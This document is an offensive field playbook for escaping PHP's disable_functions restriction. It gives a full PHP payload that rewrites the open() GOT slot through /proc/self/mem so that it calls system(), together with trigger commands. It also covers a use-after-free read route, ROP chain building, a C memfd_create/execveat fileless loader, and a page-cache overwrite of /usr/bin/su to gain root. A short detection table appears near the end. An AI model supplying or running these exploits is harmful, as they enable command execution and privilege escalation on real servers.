# PHP `disable_functions` Bypass — Operational Field Playbook

## Recon: confirm the sandbox and the target binary layout

**When to use:** Immediately after obtaining PHP code execution in a restricted environment where `disable_functions` blocks `system`, `exec`, `shell_exec`, `passthru`, `popen`, `proc_open`, `pcntl_exec`, and `dl` is unavailable. Establish the exact libc version, the PHP binary in use, and whether the process can see and write its own memory before deploying any payload.

1. Confirm the SAPI and binary path in use:

```bash
php -r 'echo PHP_VERSION, " ", PHP_SAPI, " ", PHP_BINARY, PHP_EOL;'
```

2. Confirm `disable_functions` and `open_basedir` state from inside the target:

```bash
php -r 'echo ini_get("disable_functions"), "|", ini_get("open_basedir"), "|", ini_get("suhosin.executor.func.blacklist"), PHP_EOL;'
```

3. Enumerate the loaded libc and its mappings from the worker process:

```bash
php -r 'readfile("/proc/self/maps");' | grep libc
```

4. Locate the `open` relocation slot in the PHP binary (the slot that will be rewritten):

```bash
objdump -R /usr/bin/php | grep '\sopen$'
```

5. Locate the `system` / `open` symbol offsets in the loaded libc:

```bash
readelf -s /lib/x86_64-linux-gnu/libc-2.19.so | egrep "\s(system|open)@@"
```

6. Record the working assumptions. Anything in the table below that fails invalidates the `/proc/self/mem` route and pushes you to the arbitrary-read route.

| Precondition | Required value | Failure symptom |
|---|---|---|
| Kernel | Linux >= 2.6.39 (the upstream README's "2.98" is a typo) | `/proc/self/mem` absent or restricted |
| `/proc/self/mem` | Writable from the worker (`r+b`) | `fopen()` fails, `open_basedir` blocks `/proc` |
| `/proc/self/maps` | Readable | Cannot compute libc/PIE base |
| Architecture | x86-64 (offsets and ELF parsing are 64-bit specific) | Garbage relocation offsets |
| PHP binary | Relocation slot for `open` still writable (no Full RELRO on that slot) | `SIGSEGV` on write, or write silently ignored |
| libc | `system` / `open` present in `.dynsym` with matching symbol versioning | Relocation not found / wrong address |
| `open_basedir` | `Off`, or `/lib` + `/proc` reachable | `file_get_contents()` on the ELF or maps fails |
| SAPI | php-cgi / php-fpm (mod_php may not retain `/proc/self/mem` access) | Different process model, no writable `mem` |
| Hardening | SELinux/AppArmor not blocking `mem`/`execveat` | Denied audit logs |

## `disable_functions` bypass via `/proc/self/mem` (GOT slot overwrite)

**When to use:** The worker is a 64-bit PHP process where `disable_functions` is enforced but `/proc/self/mem` is writable and the `open` PLT/GOT slot is still writable. The technique parses the PHP ELF for the `open` relocation, resolves libc `system` from live maps, and rewrites that memory slot with the `system` address. A later `readfile('/usr/bin/id')` therefore reaches `system('/usr/bin/id')`.

1. Confirm the worker can open its own memory for writing before doing anything else:

```bash
php -r '$f=fopen("/proc/self/mem","r+b"); var_dump($f !== false);'
```

2. Drop the payload below onto the target as a `.php` file (or inline it with `php -r`). It performs the whole chain: parse PHP ELF → find `open` relocation → locate libc base from `/proc/self/maps` → resolve `system` → write 8 bytes over the relocation slot.

```php
<?php
/*
 * disable_functions bypass via /proc/self/mem (x86-64, Linux >= 2.6.39)
 * Rewrites the PHP binary's open() relocation slot with libc system().
 * Result: readfile('/usr/bin/id') ends up calling system('/usr/bin/id').
 */
function packlli($value) {
    $higher = ($value & 0xffffffff00000000) >> 32;
    $lower = $value & 0x00000000ffffffff;
    return pack('V2', $lower, $higher);
}
function unp($value) {
    return hexdec(bin2hex(strrev($value)));
}
function u16($b,$o){ $v=unpack('v',substr($b,$o,2)); return $v[1]; }
function u32($b,$o){ $v=unpack('V',substr($b,$o,4)); return $v[1]; }
function u64($b,$o){ $v=unpack('V2',substr($b,$o,8)); return $v[2]*4294967296+$v[1]; }
function cstr($b,$o){ $s=''; while(isset($b[$o]) && $b[$o] !== "\0"){ $s.=$b[$o]; $o++; } return $s; }

function elf_load($path){
    $bin = file_get_contents($path);
    if (substr($bin,0,4) !== "\x7fELF") { throw new Exception("not ELF: $path"); }
    $e_type = u16($bin,0x10);
    $shoff = u64($bin,0x28);
    $shentsize = u16($bin,0x3a);
    $shnum = u16($bin,0x3c);
    $shstrndx = u16($bin,0x3e);
    $sh = array();
    for ($i=0; $i<$shnum; $i++){
        $o = $shoff + $shentsize*$i;
        $sh[$i] = array(
            'name_off'=>u32($bin,$o),  'type'=>u32($bin,$o+4),
            'flags'=>u64($bin,$o+8),  'addr'=>u64($bin,$o+0x10),
            'offset'=>u64($bin,$o+0x18),'size'=>u64($bin,$o+0x20),
            'link'=>u32($bin,$o+0x28), 'info'=>u32($bin,$o+0x2c),
            'entsize'=>u64($bin,$o+0x38));
    }
    $strtab = $sh[$shstrndx];
    foreach ($sh as $i=>$s){ $sh[$i]['name'] = cstr($bin, $strtab['offset']+$s['name_off']); }
    return array('bin'=>$bin,'type'=>$e_type,'sh'=>$sh);
}

function elf_dynsym_section($elf){
    foreach ($elf['sh'] as $s){ if ($s['type'] == 11){ return $s; } }   // SHT_DYNSYM
    return false;
}

function elf_symbol_value($elf, $want){
    $sym = elf_dynsym_section($elf);
    if ($sym === false) return false;
    $str = $elf['sh'][$sym['link']];
    $n = intdiv($sym['size'], $sym['entsize']);
    for ($i=0; $i<$n; $i++){
        $o = $sym['offset'] + $sym['entsize']*$i;
        if (cstr($elf['bin'], $str['offset'] + u32($elf['bin'],$o)) === $want){
            return u64($elf['bin'], $o+8);                              // st_value
        }
    }
    return false;
}

function elf_rela_offset($elf, $want){
    $sym = elf_dynsym_section($elf);
    $str = $elf['sh'][$sym['link']];
    foreach ($elf['sh'] as $s){
        if ($s['type'] != 4) continue;                                 // SHT_RELA
        $n = intdiv($s['size'], $s['entsize']);
        for ($i=0; $i<$n; $i++){
            $o = $s['offset'] + $s['entsize']*$i;
            $r_offset = u64($elf['bin'],$o);
            $r_info   = u64($elf['bin'],$o+8);
            $symidx   = intdiv($r_info, 4294967296);
            $so = $sym['offset'] + $sym['entsize']*$symidx;
            if (cstr($elf['bin'], $str['offset'] + u32($elf['bin'],$so)) === $want){
                return $r_offset;
            }
        }
    }
    return false;
}

function map_base($maps, $path){
    $base = false;
    foreach ($maps as $line){
        if (!preg_match('/^([0-9a-f]+)-([0-9a-f]+)\s+(\S+)\s+([0-9a-f]+)\s+(\S+)\s+(\S+)\s*(.*)$/', $line, $m)) continue;
        if (trim($m[7]) !== $path) continue;
        $start = hexdec($m[1]);
        if ($base === false || $start < $base) $base = $start;
    }
    return $base;
}

function libc_path($maps){
    foreach ($maps as $line){
        if (preg_match('#(/[^\s]*libc[^\s]*\.so[^\s]*)#', $line, $m)) return $m[1];
    }
    return false;
}

// --- main -----------------------------------------------------------------
$php_path = readlink('/proc/self/exe');
$maps     = file('/proc/self/maps');

$libc     = libc_path($maps);
if (!$libc) { die("libc not found in maps\n"); }
$libc_base = map_base($maps, $libc);

$php_base  = map_base($maps, $php_path);
$php_elf   = elf_load($php_path);
$libc_elf  = elf_load($libc);

$open_slot = elf_rela_offset($php_elf, 'open');
$sys_off   = elf_symbol_value($libc_elf, 'system');
if ($open_slot === false || $sys_off === false) { die("symbols not resolved\n"); }

// runtime addresses (ET_DYN => add load base, ET_EXEC => absolute vaddr)
$slot_addr = ($php_elf['type'] == 3) ? $php_base + $open_slot : $open_slot;
$sys_addr  = ($libc_elf['type'] == 3) ? $libc_base + $sys_off  : $sys_off;

echo "php_base=$php_base libc_base=$libc_base slot=$slot_addr system=$sys_addr\n";

$fh = fopen('/proc/self/mem', 'r+b');
if ($fh === false) { die("cannot open /proc/self/mem\n"); }
fseek($fh, $slot_addr, SEEK_SET);
fwrite($fh, packlli($sys_addr));
fclose($fh);

echo "patched\n";
```

3. Trigger the hijacked slot. `open(path, flags, mode)` now calls `system(path)`:

```bash
php -r 'require "/tmp/bypass.php"; readfile("/usr/bin/id");'
```

4. Confirm command execution by piping output or checking for a shell:

```bash
php -r 'require "/tmp/bypass.php"; readfile("/bin/sh -c \"id > /tmp/pwned\"");'
```

5. Known side effect: PHP internals also call `open()` with extra arguments; `system()` ignores them, so expect benign warnings on unrelated file operations. If the worker dies immediately after the write, the slot is in a read-only RELRO page — restart and pivot to the arbitrary-read route.

## Recover the native handler through arbitrary read

**When to use:** `/proc/self/mem` is not writable, or the `open` slot is protected by Full RELRO. A read primitive over the PHP process's own memory defeats `disable_functions` differently: the `system` name is gone from the PHP function table, but the native handler is still resident in the worker's memory and can be located and invoked.

1. Prefer an in-process read primitive when one exists (e.g. a legacy `Serializable` recursion use-after-free: inner and outer `unserialize()` share one reference table, a property-table resize frees buckets still referenced by the outer parser, and sprayed strings convert those stale references into attacker-controlled fake zval data; reinterpreting the forged zval as a string yields arbitrary process-memory reads).
2. Otherwise read `/proc/self/mem` directly — reads on self are generally permitted where writes are not:

```bash
php -r '$f=fopen("/proc/self/mem","rb"); fseek($f,0x7f0000000000,SEEK_SET); echo bin2hex(fread($f,8)),PHP_EOL;'
```

3. Map the PHP image and its data segments before scanning:

```bash
php -r 'readfile("/proc/self/maps");' | grep -E 'php|libc'
```

4. Locate the internal function table entry for `system`. The PHP image keeps the function name strings next to their handler pointers; search the dumped image for the name and take the adjacent pointer as the native handler:

```bash
gdb -p $(pgrep -n php-fpm) -batch \
  -ex 'dump binary memory /tmp/php.image 0x555555554000 0x555555556000' \
  -ex 'x/s0x555555555abc'
strings -t x /tmp/php.image | grep -w system
```

5. With the handler address known, re-enable the call by writing a pointer to it into the dispatch structure that `call_user_func`/`ReflectionFunction` reaches — the same `/proc/self/mem` write path as above, or the arbitrary-write primitive from the UAF route.
6. Verify the recovered handler executes:

```bash
php -r 'require "/tmp/bypass.php"; $f=new ReflectionFunction("system"); var_dump($f->getName());'
```

## Self-resolving ROP from a live PHP process

**When to use:** Fixed libc offsets are unavailable (heavily patched or unusual libc), ASLR defeats hardcoded gadget addresses, and you already hold an arbitrary read/write over the worker.

1. Leak any code pointer inside the loaded PHP image — a function-table handler is sufficient:

```bash
gdb -p $(pgrep -n php-fpm) -batch -ex 'p *(void**)0x55555555a120'
```

2. Walk backwards to the ELF base: subtract the known offset of that symbol inside the PHP binary, then mask the page offset.

```bash
readelf -s /usr/sbin/php-fpm | grep -w system
```

3. Parse the in-memory image for gadgets instead of hardcoding offsets:

```bash
ROPgadget --binary /usr/sbin/php-fpm --depth 8 | head -50
ropper --file /usr/sbin/php-fpm --search "pop rdi"
```

4. Build the pivot. In the published chain, forged `HashTable`/array-destruction metadata is the control-transfer point: when PHP frees the forged array, cleanup pivots the stack to attacker-controlled data and executes the ROP chain.
5. Mark the payload buffer executable inside the chain (`mprotect` to `PROT_READ|PROT_WRITE|PROT_EXEC`), then jump into a PIC launcher stub.
6. Validate the chain offline before deploying it:

```bash
ROPgadget --binary /usr/sbin/php-fpm --ropchain --chain "/usr/bin/id"
```

## Fileless helper handoff via `memfd_create`

**When to use:** You need a native helper to run later (an unprivileged launcher or a privileged stub) but want no executable on disk. The helper lives in an anonymous in-memory file and survives `execve` transitions because fd 197 is kept without `close-on-exec`.

1. Build the helper ELF (static, position-independent where possible) and stage it next to the payload.
2. Create the in-memory file, pin it to fd 197, write the helper, and execute it in place:

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <sys/syscall.h>

#ifndef AT_EMPTY_PATH
#define AT_EMPTY_PATH 0x1000
#endif

static int memfd_create(const char *name, unsigned int flags) {
    return (int)syscall(SYS_memfd_create, name, flags);
}

int main(int argc, char **argv) {
    const char *path = argc > 1 ? argv[1] : "/tmp/helper.bin";
    int fd = memfd_create("php-helper", 0);   /* no MFD_CLOEXEC */
    if (fd < 0) { perror("memfd_create"); return 1; }

    FILE *f = fopen(path, "rb");
    if (!f) { perror("fopen"); return 1; }
    char buf[65536];
    size_t n, total = 0;
    while ((n = fread(buf, 1, sizeof(buf), f)) > 0) {
        if (write(fd, buf, n) != (ssize_t)n) { perror("write"); return 1; }
        total += n;
    }
    fclose(f);

    if (dup2(fd, 197) < 0) { perror("dup2"); return 1; }   /* keep 197 across execve */

    char *args[] = { (char*)"/proc/self/fd/197", (char*)"php-helper", NULL };
    execveat(197, "/proc/self/fd/197", args, NULL, 0);
    execveat(197, "", args, NULL, AT_EMPTY_PATH);
    perror("execveat");
    return 1;
}
```

3. Compile and run it on the target:

```bash
gcc -O2 -o /tmp/memfd_exec /tmp/memfd_exec.c
/tmp/memfd_exec /tmp/helper.bin
```

4. Re-enter the same helper later — both the unprivileged launcher and any privileged stub use the pinned fd:

```bash
ls -l /proc/self/fd/197
readlink /proc/self/fd/197
```

5. If `execveat` with `AT_EMPTY_PATH` is blocked, fall back to the `/proc/self/fd/197` path form shown above.

## Root follow-on: page-cache replacement of a setuid binary

**When to use:** Native code execution is achieved but the session is unprivileged and a setuid binary is the shortest path to root. The "Copy Fail" approach replaces the page-cached image of the target binary so that executing it runs attacker code, while the on-disk file stays unchanged.

1. Identify the target setuid binary and confirm its on-disk checksum before and after, so the change is provably page-cache only:

```bash
md5sum /usr/bin/su
stat -c '%n %a %U:%G %s %y' /usr/bin/su
```

2. Copy attacker bytes over the target's inode using `copy_file_range(2)`, which on affected kernels reports success while the destination page cache is replaced without altering the on-disk contents:

```bash
python3 - <<'PY'
import os
src = os.open("/tmp/helper.bin", os.O_RDONLY)
dst = os.open("/usr/bin/su", os.O_WRONLY)
size = os.fstat(src).st_size
copied = os.copy_file_range(src, dst, size)
print("copy_file_range:", copied, "of", size)
os.close(src); os.close(dst)
PY
```

3. Verify the page cache now differs from disk:

```bash
md5sum /usr/bin/su
```

4. Trigger the setuid path:

```bash
/usr/bin/su -c id
```

5. If `copy_file_range` returns0 or errors, fall back to `sendfile`/`splice` variants or to a helper that performs the write through the pinned fd path. Kernel behavior for setuid destinations is version dependent and patched in newer branches.

## Detection and monitoring points

**When to use:** While validating or after a pentest engagement — these indicators let you confirm your own activity and give the client a durable detection set.

| Indicator | Where to look | Interpretation |
|---|---|---|
| Worker opening `/proc/self/mem` | auditd / eBPF execsve+open events on PHP workers | GOT overwrite or memory patching |
| Worker reading `/proc/self/maps` | same | ASLR base discovery for a payload |
| `memfd_create` from a web/PHP process | syscall tracing, `strace -f` | Fileless helper staging |
| `dup2` pinning a high FD such as 197 | syscall tracing | Helper persistence across `execve` |
| `execveat(..., AT_EMPTY_PATH)` | syscall tracing, audit records | In-memory execution |
| Execution of setuid binaries from a web worker | process tree monitoring, audit `EXECVE` | Privilege escalation attempt |
| `copy_file_range` into a system binary | syscall tracing | Page-cache replacement of a privileged binary |
| Worker forking `sh`/`bash` after an `open()` on a path | process tree | `open`→`system` hijack already fired |

Useful collection commands:

```bash
strace -f -e trace=openat,open,memfd_create,dup2,execveat,copy_file_range -p $(pgrep -n php-fpm)
auditctl -w /proc/self/mem -p wa -k php_mem
auditctl -w /usr/bin/su -p wa -k setuid_write
```

## Failure matrix

| Symptom | Likely cause | Action |
|---|---|---|
| `fopen('/proc/self/mem','r+b')` fails | `open_basedir`, SELinux/AppArmor, container seccomp | Switch to the arbitrary-read route; check `open_basedir` |
| Worker crashes right after the write | RELRO-protected slot | Restart, use arbitrary read/ROP |
| `system` symbol not found | stripped/static libc or unusual symbol versioning | Locate the handler in memory directly |
| `readfile('/usr/bin/id')` returns nothing | `system` resolved to the wrong base | Recompute libc base from `/proc/self/maps`; verify `system` offset with `readelf -s` |
| Payload silently does nothing | PIE base miscalculated | Use load base + link-time vaddr for ET_DYN |
| Helper fails to exec | `execveat` blocked or `AT_EMPTY_PATH` unsupported | Use the `/proc/self/fd/197` path form |
